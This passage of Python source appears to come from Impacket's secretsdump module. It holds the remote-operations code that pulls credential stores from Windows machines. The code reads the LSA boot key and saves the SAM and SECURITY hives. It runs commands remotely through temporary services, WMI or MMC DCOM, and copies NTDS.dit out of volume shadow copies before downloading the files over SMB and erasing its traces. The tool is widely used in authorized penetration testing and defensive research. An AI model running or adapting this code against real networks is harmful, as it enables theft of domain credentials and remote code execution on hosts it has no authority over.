            LOG.debug('Search Filter=%s' % searchFilter)
            sc = SimplePagedResultsControl(size=100)
            resp = self.__ldapConnection.search(searchFilter=searchFilter, attributes=['msDS-PrincipalName','objectSid'], sizeLimit=0, searchControls=[sc])
        except LDAPSearchError:
            raise

        self.__ldapConnection.close()

        for item in resp:
            if isinstance(item, SearchResultEntry):
                msDSPrincipalName = ''
                userSid = ''
                try:
                    for attribute in item['attributes']:
                        if str(attribute['type']) == 'msDS-PrincipalName':
                            msDSPrincipalName = attribute['vals'][0].asOctets().decode('utf-8')
                        if str(attribute['type']) == 'objectSid':
                            tsid = SID(attribute['vals'][0].asOctets())
                            userSid = tsid.formatCanonical()
                except Exception as e:
                    LOG.debug("Exception", exc_info=True)
                    LOG.error('Skipping item, cannot process due to error %s' % str(e))
                    pass
                else:
                    LOG.debug('DA msDS-PrincipalName: %s, SID: %s' % (msDSPrincipalName, userSid))
                    domainUsers.append([msDSPrincipalName, userSid])

        return domainUsers

    def getDomainSid(self):
        if self.__domainSid is not None:
            return self.__domainSid

        if self.__samr is None:
            self.connectSamr(self.getMachineNameAndDomain()[1])

        return self.__domainSid

    def getDomainHandle(self):
        return self.__domainHandle

    def getMachineKerberosSalt(self):
        """
        Returns Kerberos salt for the current connection if
        we have the correct information
        """
        if self.__smbConnection.getServerName() == '':
            host, _ = self.getMachineNameAndDomain()
            remoteName = self.__smbConnection.getRemoteName()
            # Check if remoteName is FQDN, otherwise it will likely be the hostname only
            if remoteName.lower().startswith(f"{host.lower()}."):
                domain = ".".join(remoteName.split(".")[1:])
            else:
                return b''
        else:
            host = self.__smbConnection.getServerName()
            domain = self.__smbConnection.getServerDNSDomainName()
        LOG.debug(f"[Secretsdump][getMachineKerberosSalt] Host: {host} / Domain FQDN: {domain}")
        salt = b'%shost%s.%s' % (domain.upper().encode('utf-8'), host.lower().encode('utf-8'), domain.lower().encode('utf-8'))
        return salt

    def getMachineNameAndDomain(self):
        if self.__smbConnection.getServerName() == '':
            # No serverName.. this is either because we're doing Kerberos
            # or not receiving that data during the login process.
            # Let's try getting it through RPC
            rpc = transport.DCERPCTransportFactory(r'ncacn_np:445[\pipe\wkssvc]')
            rpc.set_smb_connection(self.__smbConnection)
            dce = rpc.get_dce_rpc()
            dce.connect()
            dce.bind(wkst.MSRPC_UUID_WKST)
            resp = wkst.hNetrWkstaGetInfo(dce, 100)
            dce.disconnect()
            return resp['WkstaInfo']['WkstaInfo100']['wki100_computername'][:-1], resp['WkstaInfo']['WkstaInfo100'][
                                                                                      'wki100_langroup'][:-1]
        else:
            return self.__smbConnection.getServerName(), self.__smbConnection.getServerDomain()

    def getDNSDomain(self):
        if self.__smbConnection.getServerDNSDomainName() == '':
            # Todo: figure out an RPC call that gives us the domain FQDN
            # instead of the NETBIOS name as NetrWkstaGetInfo does
            return b''
        else:
            return self.__smbConnection.getServerDNSDomainName()

    def getDefaultLoginAccount(self):
        try:
            ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon')
            keyHandle = ans['phkResult']
            dataType, dataValue = rrp.hBaseRegQueryValue(self.__rrp, keyHandle, 'DefaultUserName')
            username = dataValue[:-1]
            dataType, dataValue = rrp.hBaseRegQueryValue(self.__rrp, keyHandle, 'DefaultDomainName')
            domain = dataValue[:-1]
            rrp.hBaseRegCloseKey(self.__rrp, keyHandle)
            if len(domain) > 0:
                return '%s\\%s' % (domain,username)
            else:
                return username
        except:
            return None

    def getServiceAccount(self, serviceName):
        try:
            # Open the service
            ans = scmr.hROpenServiceW(self.__scmr, self.__scManagerHandle, serviceName)
            serviceHandle = ans['lpServiceHandle']
            resp = scmr.hRQueryServiceConfigW(self.__scmr, serviceHandle)
            account = resp['lpServiceConfig']['lpServiceStartName'][:-1]
            scmr.hRCloseServiceHandle(self.__scmr, serviceHandle)
            if account.startswith('.\\'):
                account = account[2:]
            return account
        except Exception as e:
            # Don't log if history service is not found, that should be normal
            if serviceName.endswith("_history") is False:
                LOG.error(e)
            return None

    def __checkServiceStatus(self):
        # Open SC Manager
        ans = scmr.hROpenSCManagerW(self.__scmr)
        self.__scManagerHandle = ans['lpScHandle']
        # Now let's open the service
        ans = scmr.hROpenServiceW(self.__scmr, self.__scManagerHandle, self.__serviceName)
        self.__serviceHandle = ans['lpServiceHandle']
        # Let's check its status
        ans = scmr.hRQueryServiceStatus(self.__scmr, self.__serviceHandle)
        if ans['lpServiceStatus']['dwCurrentState'] == scmr.SERVICE_STOPPED:
            LOG.info('Service %s is in stopped state'% self.__serviceName)
            self.__shouldStop = True
            self.__started = False
        elif ans['lpServiceStatus']['dwCurrentState'] == scmr.SERVICE_RUNNING:
            LOG.debug('Service %s is already running'% self.__serviceName)
            self.__shouldStop = False
            self.__started  = True
        else:
            raise Exception('Unknown service state 0x%x - Aborting' % ans['CurrentState'])

        # Let's check its configuration if service is stopped, maybe it's disabled :s
        if self.__started is False:
            ans = scmr.hRQueryServiceConfigW(self.__scmr,self.__serviceHandle)
            if ans['lpServiceConfig']['dwStartType'] == 0x4:
                LOG.info('Service %s is disabled, enabling it'% self.__serviceName)
                self.__disabled = True
                scmr.hRChangeServiceConfigW(self.__scmr, self.__serviceHandle, dwStartType = 0x3)
            LOG.info('Starting service %s' % self.__serviceName)
            scmr.hRStartServiceW(self.__scmr,self.__serviceHandle)
            # Wait (up to 5 seconds) for the service to be running before connecting to winreg
            startTime = time.time()
            while scmr.hRQueryServiceStatus(self.__scmr, self.__serviceHandle)['lpServiceStatus']['dwCurrentState'] != scmr.SERVICE_RUNNING:
                if time.time() - startTime > 5:
                    LOG.warning('Service %s is still not running after 5 seconds' % self.__serviceName)
                    break
                time.sleep(0.1)

    def enableRegistry(self):
        self.__connectSvcCtl()
        self.__checkServiceStatus()
        self.__connectWinReg()

    def __restore(self):
        # First of all stop the service if it was originally stopped
        if self.__shouldStop is True:
            LOG.info('Stopping service %s' % self.__serviceName)
            try:
                scmr.hRControlService(self.__scmr, self.__serviceHandle, scmr.SERVICE_CONTROL_STOP)
            except DCERPCException as e:
                # Not running (e.g. starting it failed in enableRegistry()): nothing to stop, go on with the restore
                # Running dependents (e.g. Dfs on a DC, after an idle stop): it cannot be stopped, go on with the restore
                if e.get_error_code() == system_errors.ERROR_DEPENDENT_SERVICES_RUNNING:
                    LOG.info('Service %s cannot be stopped, other running services depend on it' % self.__serviceName)
                elif e.get_error_code() != system_errors.ERROR_SERVICE_NOT_ACTIVE:
                    raise
            self.__shouldStop = False
        if self.__disabled is True:
            LOG.info('Restoring the disabled state for service %s' % self.__serviceName)
            scmr.hRChangeServiceConfigW(self.__scmr, self.__serviceHandle, dwStartType = 0x4)
            self.__disabled = False
        if self.__serviceDeleted is False and self.__tmpServiceName is not None:
            # Check again the service we created does not exist, starting a new connection
            # Why?.. Hitting CTRL+C might break the whole existing DCE connection
            try:
                rpc = transport.DCERPCTransportFactory(r'ncacn_np:%s[\pipe\svcctl]' % self.__smbConnection.getRemoteHost())
                if hasattr(rpc, 'set_credentials'):
                    # This method exists only for selected protocol sequences.
                    rpc.set_credentials(*self.__smbConnection.getCredentials())
                    rpc.set_kerberos(self.__doKerberos, self.__kdcHost)
                self.__scmr = rpc.get_dce_rpc()
                self.__scmr.connect()
                self.__scmr.bind(scmr.MSRPC_UUID_SCMR)
                # Open SC Manager
                ans = scmr.hROpenSCManagerW(self.__scmr)
                self.__scManagerHandle = ans['lpScHandle']
                # Now let's open the service
                resp = scmr.hROpenServiceW(self.__scmr, self.__scManagerHandle, self.__tmpServiceName)
                service = resp['lpServiceHandle']
                scmr.hRDeleteService(self.__scmr, service)
                self.__serviceDeleted = True
                scmr.hRControlService(self.__scmr, service, scmr.SERVICE_CONTROL_STOP)
                scmr.hRCloseServiceHandle(self.__scmr, service)
                scmr.hRCloseServiceHandle(self.__scmr, self.__serviceHandle)
                scmr.hRCloseServiceHandle(self.__scmr, self.__scManagerHandle)
                rpc.disconnect()
            except Exception as e:
                # If service is stopped it'll trigger an exception
                # If service does not exist it'll trigger an exception
                # So. we just wanna be sure we delete it, no need to
                # show this exception message
                if str(e).find('ERROR_SERVICE_DOES_NOT_EXIST') >= 0:
                    # Nothing left to delete, so a later call must not open a new connection for it
                    self.__serviceDeleted = True

    def finish(self):
        # Safe to call more than once: each step is marked as done once it succeeds, so a later call only retries what failed
        self.__restore()
        if self.__rrp is not None:
            self.__rrp.disconnect()
            self.__rrp = None
        if self.__drsr is not None:
            self.__drsr.disconnect()
            self.__drsr = None
        if self.__samr is not None:
            self.__samr.disconnect()
            self.__samr = None
        if self.__lsa is not None:
            self.__lsa.disconnect()
            self.__lsa = None
        if self.__scmr is not None:
            try:
                self.__scmr.disconnect()
            except Exception as e:
                if str(e).find('STATUS_INVALID_PARAMETER') >=0:
                    pass
                else:
                    raise
            self.__scmr = None

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc_value, traceback):
        # Restore the remote state (RemoteRegistry service, RPC handles) when leaving the with block, even after an error
        try:
            self.finish()
        except Exception as e:
            # A cleanup failure must not hide the exception raised inside the with block
            if exc_type is None:
                raise
            LOG.error('Error while restoring the remote state: %s' % str(e))

    def getBootKey(self):
        bootKey = b''
        ans = rrp.hOpenLocalMachine(self.__rrp)
        self.__regHandle = ans['phKey']
        for key in ['JD','Skew1','GBG','Data']:
            LOG.debug('Retrieving class info for %s'% key)
            ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SYSTEM\\CurrentControlSet\\Control\\Lsa\\%s' % key)
            keyHandle = ans['phkResult']
            ans = rrp.hBaseRegQueryInfoKey(self.__rrp,keyHandle)
            bootKey = bootKey + b(ans['lpClassOut'][:-1])
            rrp.hBaseRegCloseKey(self.__rrp, keyHandle)

        transforms = [ 8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7 ]

        bootKey = unhexlify(bootKey)

        for i in range(len(bootKey)):
            self.__bootKey += bootKey[transforms[i]:transforms[i]+1]

        LOG.info('Target system bootKey: 0x%s' % hexlify(self.__bootKey).decode('utf-8'))

        return self.__bootKey

    def checkNoLMHashPolicy(self):
        LOG.debug('Checking NoLMHash Policy')
        ans = rrp.hOpenLocalMachine(self.__rrp)
        self.__regHandle = ans['phKey']

        ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SYSTEM\\CurrentControlSet\\Control\\Lsa')
        keyHandle = ans['phkResult']
        try:
            dataType, noLMHash = rrp.hBaseRegQueryValue(self.__rrp, keyHandle, 'NoLmHash')
        except:
            noLMHash = 0

        if noLMHash != 1:
            LOG.debug('LMHashes are being stored')
            return False

        LOG.debug('LMHashes are NOT being stored')
        return True

    def __retrieveHive(self, hiveName):
        tmpFileName = ''.join([random.choice(string.ascii_letters) for _ in range(8)]) + '.tmp'
        ans = rrp.hOpenLocalMachine(self.__rrp)
        regHandle = ans['phKey']
        try:
            ans = rrp.hBaseRegCreateKey(self.__rrp, regHandle, hiveName)
        except:
            raise Exception("Can't open %s hive" % hiveName)
        keyHandle = ans['phkResult']
        rrp.hBaseRegSaveKey(self.__rrp, keyHandle, '..\\Temp\\'+tmpFileName)
        rrp.hBaseRegCloseKey(self.__rrp, keyHandle)
        rrp.hBaseRegCloseKey(self.__rrp, regHandle)
        # Now let's open the remote file, so it can be read later
        remoteFileName = RemoteFile(self.__smbConnection, 'Temp\\'+tmpFileName)
        return remoteFileName

    def saveSAM(self):
        LOG.debug('Saving remote SAM database')
        return self.__retrieveHive('SAM')

    def saveSECURITY(self):
        LOG.debug('Saving remote SECURITY database')
        return self.__retrieveHive('SECURITY')

    def __smbExec(self, command):
        self.__serviceDeleted = False
        resp = scmr.hRCreateServiceW(self.__scmr, self.__scManagerHandle, self.__tmpServiceName, self.__tmpServiceName,
                                     lpBinaryPathName=command)
        service = resp['lpServiceHandle']
        try:
            scmr.hRStartServiceW(self.__scmr, service)
        except:
            pass
        scmr.hRDeleteService(self.__scmr, service)
        self.__serviceDeleted = True
        scmr.hRCloseServiceHandle(self.__scmr, service)

    def __getInterface(self, interface, resp):
        # Now let's parse the answer and build an Interface instance
        objRefType = OBJREF(b''.join(resp))['flags']
        objRef = None
        if objRefType == FLAGS_OBJREF_CUSTOM:
            objRef = OBJREF_CUSTOM(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_HANDLER:
            objRef = OBJREF_HANDLER(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_STANDARD:
            objRef = OBJREF_STANDARD(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_EXTENDED:
            objRef = OBJREF_EXTENDED(b''.join(resp))
        else:
            logging.error("Unknown OBJREF Type! 0x%x" % objRefType)

        return IRemUnknown2(
            INTERFACE(interface.get_cinstance(), None, interface.get_ipidRemUnknown(), objRef['std']['ipid'],
                      oxid=objRef['std']['oxid'], oid=objRef['std']['oxid'],
                      target=interface.get_target()))

    def __mmcExec(self,command):
        command = command.replace('%COMSPEC%', 'c:\\windows\\system32\\cmd.exe')
        username, password, domain, lmhash, nthash, aesKey, _, _ = self.__smbConnection.getCredentials()
        dcom = DCOMConnection(self.__smbConnection.getRemoteHost(), username, password, domain, lmhash, nthash, aesKey,
                              oxidResolver=False, doKerberos=self.__doKerberos, kdcHost=self.__kdcHost)
        iInterface = dcom.CoCreateInstanceEx(string_to_bin('49B2791A-B1AE-4C90-9B8E-E860BA07F889'), IID_IDispatch)
        iMMC = IDispatch(iInterface)

        resp = iMMC.GetIDsOfNames(('Document',))

        dispParams = DISPPARAMS(None, False)
        dispParams['rgvarg'] = NULL
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 0
        dispParams['cNamedArgs'] = 0
        resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])

        iDocument = IDispatch(self.__getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        resp = iDocument.GetIDsOfNames(('ActiveView',))
        resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])

        iActiveView = IDispatch(self.__getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        pExecuteShellCommand = iActiveView.GetIDsOfNames(('ExecuteShellCommand',))[0]

        pQuit = iMMC.GetIDsOfNames(('Quit',))[0]

        dispParams = DISPPARAMS(None, False)
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 4
        dispParams['cNamedArgs'] = 0
        arg0 = VARIANT(None, False)
        arg0['clSize'] = 5
        arg0['vt'] = VARENUM.VT_BSTR
        arg0['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg0['_varUnion']['bstrVal']['asData'] = 'c:\\windows\\system32\\cmd.exe'

        arg1 = VARIANT(None, False)
        arg1['clSize'] = 5
        arg1['vt'] = VARENUM.VT_BSTR
        arg1['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg1['_varUnion']['bstrVal']['asData'] = 'c:\\'

        arg2 = VARIANT(None, False)
        arg2['clSize'] = 5
        arg2['vt'] = VARENUM.VT_BSTR
        arg2['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg2['_varUnion']['bstrVal']['asData'] = command[len('c:\\windows\\system32\\cmd.exe'):]

        arg3 = VARIANT(None, False)
        arg3['clSize'] = 5
        arg3['vt'] = VARENUM.VT_BSTR
        arg3['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg3['_varUnion']['bstrVal']['asData'] = '7'
        dispParams['rgvarg'].append(arg3)
        dispParams['rgvarg'].append(arg2)
        dispParams['rgvarg'].append(arg1)
        dispParams['rgvarg'].append(arg0)

        iActiveView.Invoke(pExecuteShellCommand, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])

        dispParams = DISPPARAMS(None, False)
        dispParams['rgvarg'] = NULL
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 0
        dispParams['cNamedArgs'] = 0

        iMMC.Invoke(pQuit, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])


    def __wmiExec(self, command):
        # Convert command to wmi exec friendly format
        command = command.replace('%COMSPEC%', 'cmd.exe')
        username, password, domain, lmhash, nthash, aesKey, _, _ = self.__smbConnection.getCredentials()
        dcom = DCOMConnection(self.__smbConnection.getRemoteHost(), username, password, domain, lmhash, nthash, aesKey,
                              oxidResolver=False, doKerberos=self.__doKerberos, kdcHost=self.__kdcHost)
        iInterface = dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login,wmi.IID_IWbemLevel1Login)
        iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
        iWbemServices= iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)
        iWbemLevel1Login.RemRelease()

        win32Process,_ = iWbemServices.GetObject('Win32_Process')
        win32Process.Create(command, '\\', None)

        dcom.disconnect()

    def __wmiCreateShadow(self, volume):
        username, password, domain, lmhash, nthash, aesKey, _, _ = self.__smbConnection.getCredentials()
        dcom = DCOMConnection(self.__smbConnection.getRemoteHost(), username, password, domain, lmhash, nthash, aesKey,
                              oxidResolver=False, doKerberos=self.__doKerberos, kdcHost=self.__kdcHost)
        iInterface = dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login,wmi.IID_IWbemLevel1Login)
        iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
        iWbemServices= iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)
        iWbemLevel1Login.RemRelease()

        win32ShadowCopy,_ = iWbemServices.GetObject('Win32_ShadowCopy')
        LOG.debug('Trying to create SS remotely via WMI')
        result = win32ShadowCopy.Create(volume, 'ClientAccessible')

        shadowId = result.ShadowID
        LOG.debug('Got ShadowID %s' % shadowId)

        dcom.disconnect()

        return shadowId

    def __wmiDeleteShadow(self, ssID):
        username, password, domain, lmhash, nthash, aesKey, _, _ = self.__smbConnection.getCredentials()
        dcom = DCOMConnection(self.__smbConnection.getRemoteHost(), username, password, domain, lmhash, nthash, aesKey,
                              oxidResolver=False, doKerberos=self.__doKerberos, kdcHost=self.__kdcHost)
        iInterface = dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login,wmi.IID_IWbemLevel1Login)
        iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
        iWbemServices = iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)
        iWbemLevel1Login.RemRelease()

        wmiPath = 'Win32_ShadowCopy.ID="%s"' % ssID
        LOG.debug('Trying to delete ShadowCopy')
        iWbemServices.DeleteInstance(wmiPath)

        dcom.disconnect()

    def __executeRemote(self, data):
        self.__tmpServiceName = ''.join([random.choice(string.ascii_letters) for _ in range(8)])
        command = self.__shell + 'echo ' + data + ' ^> ' + self.__output + ' > ' + self.__batchFile + ' & ' + \
                  self.__shell + self.__batchFile
        command += ' & ' + 'del ' + self.__batchFile

        LOG.debug('ExecuteRemote command: %s' % command)
        if self.__execMethod == 'smbexec':
            self.__smbExec(command)
        elif self.__execMethod == 'wmiexec':
            self.__wmiExec(command)
        elif self.__execMethod == 'mmcexec':
            self.__mmcExec(command)
        else:
            raise Exception('Invalid exec method %s, aborting' % self.__execMethod)


    def __answer(self, data):
        self.__answerTMP += data

    def __getLastVSS(self, forDrive=None):
        if forDrive:
            command = '%COMSPEC% /C vssadmin list shadows /for=' + forDrive
        else:
            command = '%COMSPEC% /C vssadmin list shadows'
        self.__executeRemote(command)
        time.sleep(5)
        tries = 0
        while True:
            try:
                self.__smbConnection.getFile('ADMIN$', 'Temp\\__output', self.__answer)
                break
            except Exception as e:
                if tries > 30:
                    # We give up
                    raise Exception('Too many tries trying to list vss shadows')
                if str(e).find('SHARING') > 0:
                    # Stuff didn't finish yet.. wait more
                    time.sleep(5)
                    tries +=1
                    pass
                else:
                    raise

        lines = self.__answerTMP.split(b'\n')
        lastShadow = b''
        lastShadowFor = b''
        lastShadowId = b''

        # Let's find the last one
        # The string used to search the shadow for drive. Wondering what happens
        # in other languages
        SHADOWFOR = b'Volume: ('
        IDSTART = b'Shadow Copy ID: {'
        IDLEN=len('3547017b-0ac9-478b-88e6-f9be7e1c11999')

        for line in lines:
           if line.find(b'GLOBALROOT') > 0:
               lastShadow = line[line.find(b'\\\\?'):][:-1]
           elif line.find(SHADOWFOR) > 0:
               lastShadowFor = line[line.find(SHADOWFOR)+len(SHADOWFOR):][:2]
           elif line.find(IDSTART) > 0:
               lastShadowId = line[line.find(IDSTART)+len(IDSTART):][:IDLEN-1]

        self.__smbConnection.deleteFile('ADMIN$', 'Temp\\__output')

        LOG.debug('__getLastVSS found last VSS %s on %s with ID of %s' % (lastShadow.decode('utf-8'), lastShadowFor.decode('utf-8'), lastShadowId.decode('utf-8')))

        return lastShadow.decode('utf-8'), lastShadowFor.decode('utf-8'), lastShadowId.decode('utf-8')

    def saveNTDS(self):
        LOG.info('Searching for NTDS.dit')
        # First of all, let's try to read the target NTDS.dit registry entry
        try:
            ans = rrp.hOpenLocalMachine(self.__rrp)
            regHandle = ans['phKey']
        except:
            # Can't open the root key
            return None

        try:
            ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SYSTEM\\CurrentControlSet\\Services\\NTDS\\Parameters')
            keyHandle = ans['phkResult']
        except:
            # Can't open the registry path, assuming no NTDS on the other end
            return None

        try:
            dataType, dataValue = rrp.hBaseRegQueryValue(self.__rrp, keyHandle, 'DSA Database file')
            ntdsLocation = dataValue[:-1]
            ntdsDrive = ntdsLocation[:2]
        except:
            # Can't open the registry path, assuming no NTDS on the other end
            return None

        rrp.hBaseRegCloseKey(self.__rrp, keyHandle)
        rrp.hBaseRegCloseKey(self.__rrp, regHandle)

        LOG.info('Registry says NTDS.dit is at %s. Calling vssadmin to get a copy. This might take some time' % ntdsLocation)
        LOG.info('Using %s method for remote execution' % self.__execMethod)
        # Get the list of remote shadows
        shadow, shadowFor, shadowId = self.__getLastVSS(forDrive=ntdsDrive)
        if shadow == '' or (shadow != '' and shadowFor != ntdsDrive):
            # No shadow, create one
            self.__executeRemote('%%COMSPEC%% /C vssadmin create shadow /For=%s' % ntdsDrive)
            shadow, shadowFor, shadowId = self.__getLastVSS(forDrive=ntdsDrive)
            shouldRemove = True
            if shadow == '' or shadowFor != ntdsDrive:
                raise Exception('Could not get a VSS')
        else:
            # There was already a shadow, let's not delete this
            shouldRemove = False

        # Now copy the ntds.dit to the temp directory
        tmpFileName = ''.join([random.choice(string.ascii_letters) for _ in range(8)]) + '.tmp'

        self.__executeRemote('%%COMSPEC%% /C copy %s%s %%SYSTEMROOT%%\\Temp\\%s' % (shadow, ntdsLocation[2:], tmpFileName))

        if shouldRemove is True:
            LOG.debug('Trying to delete shadow copy using command : %%COMSPEC%% /C vssadmin delete shadows /shadow="{%s}" /Quiet' % shadowId)
            self.__executeRemote('%%COMSPEC%% /C vssadmin delete shadows /shadow="{%s}" /Quiet' % shadowId)


        tries = 0
        while True:
            try:
                self.__smbConnection.deleteFile('ADMIN$', 'Temp\\__output')
                break
            except Exception as e:
                if tries >= 30:
                    raise e
                if str(e).find('STATUS_OBJECT_NAME_NOT_FOUND') >= 0 or str(e).find('STATUS_SHARING_VIOLATION') >=0:
                    tries += 1
                    time.sleep(5)
                    pass
                else:
                    logging.error('Cannot delete target file \\\\%s\\ADMIN$\\Temp\\__output: %s' % (self.__smbConnection.getRemoteHost(), str(e)))
                    pass

        remoteFileName = RemoteFile(self.__smbConnection, 'Temp\\%s' % tmpFileName)

        return remoteFileName

    def __getSnapshotTokens(self, share):
        # FSCTL_SRV_ENUMERATE_SNAPSHOTS returns the tokens in the @GMT-YYYY.MM.DD-HH.MM.SS form,
        # which is the form expected as an SMB path component to access a snapshot.
        return self.__smbConnection.listSnapshots(self.__smbConnection.connectTree(share), '/')

    def __createShadowAndGetToken(self, volume, share='ADMIN$'):
        # Returns the token of the Shadow Snapshot just created. Enumerating the tokens before and
        # after the creation avoids picking a pre-existing snapshot, since listSnapshots() may
        # return older snapshots first.
        tokensBefore = self.__getSnapshotTokens(share)

        ssID = self.__wmiCreateShadow(volume)

        for _ in range(5):
            tokensAfter = self.__getSnapshotTokens(share)
            newTokens = [t for t in tokensAfter if t not in tokensBefore]
            if len(newTokens) > 0:
                return ssID, newTokens[-1]
            time.sleep(1)

        raise Exception('Could not find the created Shadow Snapshot through SMB')

    @staticmethod
    def __normalizeVolume(volume):
        # Accepts 'C:', 'C:\' and returns 'C:\'
        return '%s:\\' % volume[0].upper()

    @staticmethod
    def __shareForVolume(volume):
        # C:\ -> C$, D:\ -> D$
        return '%s$' % volume[0].upper()

    @staticmethod
    def __splitVolumeAndPath(path):
        # 'D:\NTDS\ntds.dit' -> ('D:', 'NTDS\ntds.dit'). Returns (None, path) if there is no
        # drive letter in the path.
        path = path.rstrip('\x00')
        if len(path) > 1 and path[1] == ':':
            return path[0].upper() + ':', path[2:].lstrip('\\/')
        return None, path.lstrip('\\/')

    def __getNTDSLocationFromSystemHive(self, systemHivePath):
        # Reads HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters\DSA Database file from the
        # SYSTEM hive, like saveNTDS() does for the -use-vss method, to find NTDS.dit when it is
        # not in the default C:\Windows\NTDS directory.
        try:
            winreg = OfflineRegistry(systemHivePath)
            try:
                currentControlSet = winreg.getValue('\\Select\\Current')
                if currentControlSet is None:
                    return None
                currentControlSet = 'ControlSet%03d' % currentControlSet[1]
                value = winreg.getValue('\\%s\\Services\\NTDS\\Parameters\\DSA Database file' % currentControlSet)
                if value is not None:
                    ntdsLocation = value[1]
                    # The offline registry parser returns REG_SZ data as raw UTF-16LE bytes
                    if isinstance(ntdsLocation, bytes):
                        ntdsLocation = ntdsLocation.decode('utf-16-le', errors='ignore')
                    return ntdsLocation.rstrip('\x00')
            finally:
                winreg.finish()
        except Exception as e:
            LOG.debug('Could not read the NTDS.dit location from the SYSTEM hive: %s' % e)
        return None

    def createSSandDownloadWMI(self, volume, localPath, NTDS=False, ntdsPath=None):
        volume = self.__normalizeVolume(volume)

        LOG.info('Creating SS')
        ssID, gmtSMBPath = self.__createShadowAndGetToken(volume)
        LOG.debug('Got SMB GMT Path: %s' % gmtSMBPath)
        LOG.debug('Performed SS via WMI and got info')

        # Array of tuples of (local path to download, remote share, remote path of file)
        paths = [('%s/SAM' % localPath, 'ADMIN$', '%s\\System32\\config\\SAM' % gmtSMBPath),
                 ('%s/SYSTEM' % localPath, 'ADMIN$', '%s\\System32\\config\\SYSTEM' % gmtSMBPath),
                 ('%s/SECURITY' % localPath, 'ADMIN$', '%s\\System32\\config\\SECURITY' % gmtSMBPath)]

        ntdsSSID = None
        try:
            for p in paths:
                LOG.debug("Downloading Remote path: %s to -> %s" % (p[2], p[0]))
                with open(p[0], 'wb') as local_file:
                    self.__smbConnection.getFile(p[1], p[2], local_file.write)

            if NTDS:
                if ntdsPath is None:
                    ntdsPath = self.__getNTDSLocationFromSystemHive('%s/SYSTEM' % localPath)
                    if ntdsPath is not None:
                        LOG.info('Registry says NTDS.dit is at %s' % ntdsPath)
                    else:
                        ntdsPath = 'Windows\\NTDS\\ntds.dit'
                        LOG.debug('Could not find the NTDS.dit location in the SYSTEM hive, using default %s' % ntdsPath)

                # The drive letter, when present, selects the volume to take the Shadow Snapshot on
                pathVolume, relativePath = self.__splitVolumeAndPath(ntdsPath)
                ntdsVolume = self.__normalizeVolume(pathVolume if pathVolume is not None else volume)

                if ntdsVolume == volume:
                    ntdsToken = gmtSMBPath
                    ntdsShare = 'ADMIN$'
                    if relativePath.lower().startswith('windows\\'):
                        # ADMIN$ is rooted at <volume>\Windows, strip it from the relative path
                        relativePath = relativePath[len('windows\\'):]
                    else:
                        # Not under the ADMIN$ root, use the volume admin share instead
                        ntdsShare = self.__shareForVolume(ntdsVolume)
                else:
                    ntdsShare = self.__shareForVolume(ntdsVolume)
                    LOG.info('Creating a second SS on %s for NTDS.dit' % ntdsVolume)
                    ntdsSSID, ntdsToken = self.__createShadowAndGetToken(ntdsVolume, ntdsShare)

                remoteNTDSPath = '%s\\%s' % (ntdsToken, relativePath)
                LOG.debug("Downloading Remote path: %s to -> %s" % (remoteNTDSPath, '%s/ntds.dit' % localPath))
                with open('%s/ntds.dit' % localPath, 'wb') as local_file:
                    self.__smbConnection.getFile(ntdsShare, remoteNTDSPath, local_file.write)
                paths.append(('%s/ntds.dit' % localPath, ntdsShare, remoteNTDSPath))
        finally:
            # The hives are already downloaded, a deletion failure must not prevent the dump
            LOG.debug('Trying to delete ShadowSnapshot')
            try:
                self.__wmiDeleteShadow(ssID)
            except Exception as e:
                LOG.warning('Could not delete ShadowSnapshot %s: %s' % (ssID, e))
            if ntdsSSID is not None:
                LOG.debug('Trying to delete NTDS.dit ShadowSnapshot')
                try:
                    self.__wmiDeleteShadow(ntdsSSID)
                except Exception as e:
                    LOG.warning('Could not delete NTDS.dit ShadowSnapshot %s: %s' % (ntdsSSID, e))

        LOG.debug('Downloaded SAM, SYSTEM and SECURITY from Shadow Snapshot. Dumping...')
        # Return a list of the local paths where SAM, SYSTEM, SECURITY (and NTDS.dit) were downloaded
        return [p[0] for p in paths]

class CryptoCommon:
    # Common crypto stuff used over different classes
    def deriveKey(self, baseKey):
        # 2.2.11.1.3 Deriving Key1 and Key2 from a Little-Endian, Unsigned Integer Key
        # Let I be the little-endian, unsigned integer.
        # Let I[X] be the Xth byte of I, where I is interpreted as a zero-base-index array of bytes.
        # Note that because I is in little-endian byte order, I[0] is the least significant byte.
        # Key1 is a concatenation of the following values: I[0], I[1], I[2], I[3], I[0], I[1], I[2].
        # Key2 is a concatenation of the following values: I[3], I[0], I[1], I[2], I[3], I[0], I[1]
        key = pack('<L',baseKey)
